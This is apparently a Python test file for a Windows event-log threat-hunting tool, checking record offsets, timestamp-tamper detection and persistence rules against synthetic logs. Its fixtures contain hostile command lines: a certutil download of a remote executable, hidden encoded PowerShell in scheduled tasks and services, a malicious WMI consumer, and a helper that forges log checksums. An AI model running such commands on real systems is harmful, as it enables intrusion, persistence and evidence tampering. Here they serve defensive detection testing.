"""Evidence locations, time handling, persistence events and damaged files. Every log here is synthetic,
written by tests/evtxwriter.py."""

import shutil
import struct
import tempfile
import zlib
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

from evtxwriter import Ev, write_evtx

from evtxhunter.evtx import Event, build_event, read_events
from evtxhunter.hunter import hunt
from evtxhunter.rules import load_builtin

T0 = datetime(2026, 10, 30, 21, 0, 0, tzinfo=timezone.utc)


class TempDir(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.dir, ignore_errors=True)

    def write(self, events, name="Security.evtx", **kw):
        path = self.dir / name
        write_evtx(path, events, **kw)
        return path


class Evidence(TempDir):
    def test_every_event_and_finding_points_at_its_record(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": "certutil -urlcache -f http://x/t",
                                                                 "SubjectUserName": "u" * 200})
                  for i in range(1, 400)]
        path = self.write(events)
        raw = path.read_bytes()
        got = list(read_events(str(path)))
        self.assertEqual(len(got), 399)
        self.assertGreater(got[-1].offset, 0x11000)              # spans more than one chunk
        for e in got:
            self.assertEqual(raw[e.offset:e.offset + 4], b"**\0\0")
            self.assertEqual(struct.unpack_from("<Q", raw, e.offset + 8)[0], e.record_id)
            self.assertEqual(e.time_source, "event_time")
            self.assertEqual(e.written, e.time)
        findings, _ = hunt([path], load_builtin())
        f = next(f for f in findings if f.rule_id == "lolbin-certutil-download")
        self.assertEqual(f.count, 399)                             # folded into one finding ...
        self.assertEqual(len(f.record_offsets), len(f.record_ids))  # ... whose evidence lists stay aligned
        self.assertEqual(len(f.record_ids), 100)
        by_id = {e.record_id: e.offset for e in got}
        self.assertEqual(f.record_offsets, [by_id[i] for i in f.record_ids])
        self.assertEqual(f.time_source, "event_time")

    def test_hidden_records_have_their_own_offset(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": f"cmd /c echo {i}"}) for i in range(1, 6)]
        path = self.write(events, hide={3})
        raw = path.read_bytes()
        hidden = next(e for e in read_events(str(path)) if e.recovered)
        self.assertEqual(hidden.record_id, 3)
        self.assertEqual(struct.unpack_from("<Q", raw, hidden.offset + 8)[0], 3)

    def test_without_a_system_time_the_record_time_is_used_and_says_so(self):
        e = build_event([], [], 7, T0)
        self.assertEqual((e.time, e.time_source), (T0, "record_written"))
        self.assertIsNone(build_event([], [], 7, None).time_source)


def records(raw: bytes) -> list[int]:
    return [m for m in range(0x1200, len(raw), 8) if raw[m:m + 4] == b"**\0\0"]


def recrc(b: bytearray, chunk: int = 0x1000) -> None:
    """Recompute a chunk's checksums the way a careful tamperer would."""
    free = struct.unpack_from("<I", b, chunk + 0x30)[0]
    struct.pack_into("<I", b, chunk + 0x34, zlib.crc32(bytes(b[chunk + 0x200:chunk + free])) & 0xFFFFFFFF)
    struct.pack_into("<I", b, chunk + 0x7C, zlib.crc32(bytes(b[chunk:chunk + 0x78] + b[chunk + 0x80:chunk + 0x200]))
                     & 0xFFFFFFFF)


class Time(TempDir):
    def test_time_steps_backwards_are_counted_in_record_id_order(self):
        times = [0, 10, 20, 5, 30, 31, 3600 * 5, 40]               # two steps back: 20 -> 5, 5h -> 40s
        path = self.write([Ev(i + 1, T0 + timedelta(seconds=t), 4624, data={"TargetUserName": "u"})
                           for i, t in enumerate(times)])
        _, stats = hunt([path], load_builtin())
        st = stats[0]
        self.assertEqual(st.backward_steps, 2)
        self.assertEqual(st.largest_backward_steps, [(7, 8, 3600 * 5 - 40), (3, 4, 15)])
        self.assertTrue(st.intact)                                # normal on real machines: not an integrity problem

    def test_an_event_time_that_differs_from_the_record_header_is_reported(self):
        path = self.write([Ev(i, T0 + timedelta(seconds=i), 4624, data={"TargetUserName": "u"}) for i in range(1, 6)])
        b = bytearray(path.read_bytes())
        rec = records(b)[2]                                       # record 3: move its header time back one hour
        ft = struct.unpack_from("<Q", b, rec + 16)[0]
        struct.pack_into("<Q", b, rec + 16, ft - 3600 * 10_000_000)
        recrc(b)
        path.write_bytes(bytes(b))
        findings, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].time_mismatches, [3])
        self.assertFalse(stats[0].intact)
        f = next(f for f in findings if f.rule_id == "time-mismatch")
        self.assertEqual((f.level, f.record_ids), ("medium", [3]))
        self.assertEqual(stats[0].bad_checksums, [])              # the checksums were forged: this check still sees it

    def test_forwarded_events_keep_the_source_machine_time(self):
        path = self.write([Ev(i, T0, 4624, channel="ForwardedEvents", data={"TargetUserName": "u"})
                           for i in range(1, 4)], name="ForwardedEvents.evtx")
        b = bytearray(path.read_bytes())
        struct.pack_into("<Q", b, records(b)[1] + 16, 0x01DD000000000000)
        recrc(b)
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].time_mismatches, [])


RULES = load_builtin()


def hits(event_id, data, channel="Security", provider="Microsoft-Windows-Security-Auditing"):
    e = Event(1, event_id, provider, channel, "WS01", T0, data=data)
    return sorted(r.id for r in RULES if r.matches(e))


class Persistence(unittest.TestCase):
    TASK_BAD = "<Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc AAAA</Arguments></Exec>"
    TASK_OK = "<Exec><Command>C:\\Program Files\\Vendor\\upd.exe</Command></Exec>"
    TASK_WINDOWS = ("<Exec><Command>%windir%\\system32\\rundll32.exe</Command><Arguments>"
                    "%windir%\\system32\\shell32.dll,Control_RunDLL</Arguments></Exec>")

    def test_scheduled_task_created_and_updated(self):
        self.assertEqual(hits(4698, {"TaskName": "\\U", "TaskContent": self.TASK_BAD}), ["scheduled-task-suspicious"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_BAD}),
                         ["scheduled-task-updated-suspicious"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_OK}), ["scheduled-task-updated"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_WINDOWS}), ["scheduled-task-updated"])

    def test_service_installs_in_both_logs(self):
        self.assertEqual(hits(4697, {"ServiceName": "x", "ServiceFileName": "%COMSPEC% /c powershell -enc AAAA"}),
                         ["service-suspicious-security"])
        self.assertEqual(hits(4697, {"ServiceName": "x", "ServiceFileName": "C:\\Windows\\System32\\drivers\\x.sys"}),
                         ["service-installed-security"])
        self.assertEqual(hits(7045, {"ServiceName": "x", "ImagePath": "C:\\Users\\Public\\s.exe"}, channel="System",
                              provider="Service Control Manager"), ["service-suspicious-imagepath"])

    def test_wmi_permanent_consumers(self):
        wmi = "Microsoft-Windows-WMI-Activity/Operational"
        cmd = {"Namespace": "//./root/subscription", "ESS": "Evil",
               "CONSUMER": 'CommandLineEventConsumer="Evil"',
               "PossibleCause": 'Binding EventFilter: instance of __EventFilter { Query = "SELECT * FROM '
                                '__InstanceModificationEvent"; }; Perm. Consumer: instance of CommandLineEventConsumer '
                                '{ CommandLineTemplate = "powershell -enc AAAA"; };'}
        log = {"Namespace": "//./root/subscription", "ESS": "SCM Event Log Filter",
               "CONSUMER": 'NTEventLogEventConsumer="SCM Event Log Consumer"', "PossibleCause": "Binding EventFilter: ..."}
        self.assertEqual(hits(5861, cmd, wmi, "Microsoft-Windows-WMI-Activity"), ["wmi-consumer-command"])
        self.assertEqual(hits(5861, log, wmi, "Microsoft-Windows-WMI-Activity"), ["wmi-permanent-subscription"])
        self.assertEqual(hits(5861, cmd, "Security"), [])          # the channel must match too

    def test_process_creation_task_update_and_log_clearing_end_to_end(self):
        with tempfile.TemporaryDirectory() as d:
            path = Path(d, "Security.evtx")
            write_evtx(path, [
                Ev(1, T0, 4688, data={"CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.50/t.exe t.exe",
                                      "SubjectUserName": "a"}),
                Ev(2, T0 + timedelta(seconds=5), 4702, data={"TaskName": "\\U", "TaskContentNew": self.TASK_BAD,
                                                              "SubjectUserName": "a"}),
                Ev(3, T0 + timedelta(seconds=9), 1102, provider="Microsoft-Windows-Eventlog",
                   data={"SubjectUserName": "a", "SubjectDomainName": "WS01"})])
            findings, _ = hunt([path], RULES)
        by = {f.rule_id: f for f in findings}
        for rid, record in (("lolbin-certutil-download", 1), ("scheduled-task-updated-suspicious", 2),
                            ("security-log-cleared", 3)):
            self.assertEqual(by[rid].record_ids, [record])
            self.assertEqual(len(by[rid].record_offsets), 1)
        self.assertEqual(by["scheduled-task-updated-suspicious"].mitre, ("T1053.005",))


if __name__ == "__main__":
    unittest.main()
